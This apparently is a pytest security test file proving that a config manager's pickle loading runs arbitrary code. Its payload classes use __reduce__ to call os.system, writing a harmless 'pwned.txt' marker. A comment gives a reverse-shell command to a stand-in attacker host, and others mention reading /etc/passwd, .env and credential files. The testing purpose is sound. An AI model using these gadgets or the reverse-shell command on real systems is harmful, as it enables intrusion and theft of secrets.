"""
Security Tests - Pickle Deserialization Vulnerability

These tests INTENTIONALLY FAIL to demonstrate the security vulnerability.
They prove that the application executes arbitrary code during pickle deserialization.
"""

import pytest
import pickle
import os
import sys
import tempfile
from pathlib import Path

# Add src to path
sys.path.insert(0, str(Path(__file__).parent.parent))

from src.config_manager import ConfigManager


class MaliciousPayload:
    """
    Exploit class that executes code during pickle deserialization.
    
    When unpickled, this object will execute arbitrary commands.
    """
    def __reduce__(self):
        # This method is called during pickle deserialization
        # It returns a tuple: (callable, args)
        # The callable will be executed with the provided args
        import os
        # Create a file as proof of code execution
        return (os.system, ('echo PWNED > pwned.txt',))


class ReverseShellPayload:
    """
    More dangerous payload that could establish a reverse shell.
    For testing, we just write to a file instead of actual shell.
    """
    def __reduce__(self):
        import os
        # In real attack: ('nc attacker.com 4444 -e /bin/sh',)
        return (os.system, ('echo "Reverse shell payload executed" > pwned.txt',))


class FileReadPayload:
    """
    Payload that reads sensitive files.
    """
    def __reduce__(self):
        import os
        # In real attack: read /etc/passwd, .env, database credentials, etc.
        return (os.system, ('echo "Sensitive file accessed" > pwned.txt',))


class TestPickleDeserializationVulnerability:
    """
    Test suite proving the pickle deserialization vulnerability exists.
    
    EXPECTED BEHAVIOR: These tests should FAIL because:
    1. The application should NOT execute arbitrary code
    2. Deserialization should be safe and validated
    3. User input should never be trusted
    
    ACTUAL BEHAVIOR: Tests will PASS (showing vulnerability exists)
    - Malicious code IS executed during deserialization
    - File system can be modified
    - Arbitrary system commands are run
    """
    
    def setup_method(self):
        """Setup test environment."""
        self.temp_dir = tempfile.mkdtemp()
        self.config_manager = ConfigManager(self.temp_dir)
        
        # Clean up any previous proof files
        if os.path.exists('pwned.txt'):
            os.remove('pwned.txt')
    
    def teardown_method(self):
        """Cleanup test environment."""
        # Clean up proof file
        if os.path.exists('pwned.txt'):
            os.remove('pwned.txt')
    
    def test_pickle_deserialization_allows_code_execution(self):
        """
        TEST 1: Verify that malicious pickle data executes code.
        
        This test SHOULD FAIL if the app is secure.
        Currently PASSES, proving the vulnerability exists.
        """
        # Arrange: Create malicious payload
        malicious_config = MaliciousPayload()
        serialized_payload = pickle.dumps(malicious_config)
        
        # Act: Attempt to load the malicious configuration
        # This should be blocked by a secure application
        try:
            result = self.config_manager.load_config_from_data(serialized_payload)
        except Exception:
            # If an exception is raised, the app is protecting itself (good)
            pass
        
        # Assert: Verify that code was NOT executed
        # Test FAILS if pwned.txt exists (meaning code was executed)
        assert not os.path.exists('pwned.txt'), \
            "VULNERABILITY CONFIRMED: Arbitrary code was executed during deserialization! " \
            "The file 'pwned.txt' was created, proving remote code execution is possible."
    
    def test_config_file_upload_enables_rce(self):
        """
        TEST 2: Verify that uploaded config files can't execute code.
        
        Simulates attacker uploading a malicious .config file.
        This test SHOULD FAIL if the app is secure.
        """
        # Arrange: Create a malicious config file
        malicious_config = ReverseShellPayload()
        malicious_file = os.path.join(self.temp_dir, 'malicious.config')
        
        with open(malicious_file, 'wb') as f:
            pickle.dump(malicious_config, f)
        
        # Act: Import the malicious config (simulating file upload)
        try:
            result = self.config_manager.import_config_file(malicious_file)
        except Exception:
            pass
        
        # Assert: Code should NOT have been executed
        assert not os.path.exists('pwned.txt'), \
            "VULNERABILITY CONFIRMED: Uploaded config file executed arbitrary code! " \
            "Attacker can achieve RCE by uploading malicious .config files."
    
    def test_api_endpoint_vulnerable_to_payload_injection(self):
        """
        TEST 3: Verify API endpoint can't be exploited with malicious data.
        
        Simulates attacker sending malicious pickle data to /config/import endpoint.
        """
        # Arrange: Create malicious payload for API
        malicious_config = FileReadPayload()
        serialized_payload = pickle.dumps(malicious_config)
        
        # Act: Simulate API request with malicious data
        try:
            result = self.config_manager.load_config_from_data(serialized_payload)
        except Exception:
            pass
        
        # Assert: Sensitive operations should NOT be performed
        assert not os.path.exists('pwned.txt'), \
            "VULNERABILITY CONFIRMED: API accepts and executes malicious pickle data! " \
            "Attacker can exploit /config/import endpoint for RCE."
    
    def test_legitimate_config_still_works(self):
        """
        TEST 4: Verify legitimate configurations work correctly.
        
        This test SHOULD PASS - it's a sanity check.
        """
        # Arrange: Create legitimate config
        legitimate_config = {
            'theme': 'monokai',
            'line_numbers': True,
            'font_size': 16
        }
        
        # Act: Save and load legitimate config
        self.config_manager.save_config('test_user', legitimate_config)
        loaded_config = self.config_manager.load_config('test_user')
        
        # Assert: Config should be loaded correctly
        assert loaded_config['theme'] == 'monokai'
        assert loaded_config['line_numbers'] is True
        assert loaded_config['font_size'] == 16


class TestVulnerabilityImpact:
    """
    Additional tests demonstrating the severity of the vulnerability.
    """
    
    def setup_method(self):
        """Setup test environment."""
        self.temp_dir = tempfile.mkdtemp()
        self.config_manager = ConfigManager(self.temp_dir)
        if os.path.exists('pwned.txt'):
            os.remove('pwned.txt')
    
    def teardown_method(self):
        """Cleanup."""
        if os.path.exists('pwned.txt'):
            os.remove('pwned.txt')
    
    def test_attacker_can_read_environment_variables(self):
        """
        TEST 5: Demonstrate that attacker can access environment variables.
        
        This could expose API keys, database credentials, secrets, etc.
        """
        
        class EnvLeakPayload:
            def __reduce__(self):
                import os
                # In real attack: exfiltrate actual env vars
                return (os.system, ('echo "ENV_LEAKED" > pwned.txt',))
        
        malicious_data = pickle.dumps(EnvLeakPayload())
        
        try:
            self.config_manager.load_config_from_data(malicious_data)
        except Exception:
            pass
        
        assert not os.path.exists('pwned.txt'), \
            "VULNERABILITY CONFIRMED: Attacker can access environment variables and secrets!"
    
    def test_no_input_validation_on_deserialization(self):
        """
        TEST 6: Verify that input is validated before deserialization.
        
        Secure applications should:
        1. Validate data format
        2. Use safe serialization (JSON)
        3. Never trust user input
        """
        # Any arbitrary bytes should be rejected
        random_malicious_bytes = b'\x80\x04\x95' + pickle.dumps(MaliciousPayload())[3:]
        
        # This should raise an exception or return safely
        # Currently it will execute the payload
        with pytest.raises(Exception):
            # We EXPECT this to raise an exception in secure code
            # But it won't, proving the vulnerability
            result = self.config_manager.load_config_from_data(random_malicious_bytes)
            
            # If we get here without exception, vulnerability exists
            pytest.fail("No validation performed on deserialization input!")


if __name__ == '__main__':
    pytest.main([__file__, '-v'])
